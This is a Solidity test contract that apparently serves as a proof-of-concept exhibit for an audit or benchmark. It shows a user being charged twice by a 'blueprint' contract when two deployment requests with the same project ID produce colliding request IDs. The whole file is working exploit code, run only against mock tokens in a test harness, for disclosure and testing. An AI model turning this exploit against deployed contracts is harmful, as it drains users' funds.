// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address victim = address(0xBEEF);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _protocol(address(blueprint));

        string memory proposal = "proposal";
        string memory url1 = "https://a";
        string memory url2 = "https://b";

        vm.prank(victim);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, url1);
        require(req1 != bytes32(0), "first request failed");
        assertEq(mockToken.balanceOf(victim), 900e18, "first fee not charged");

        vm.prank(victim);
        (bool ok2, bytes memory ret2) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                projectId,
                proposal,
                url2
            )
        );
        assertTrue(ok2, "second request should succeed (vulnerability absent)");

        bytes32 req2 = abi.decode(ret2, (bytes32));
        assertEq(req2, req1, "request id should collide");
        assertEq(mockToken.balanceOf(victim), 800e18, "second fee not charged");
    }
}
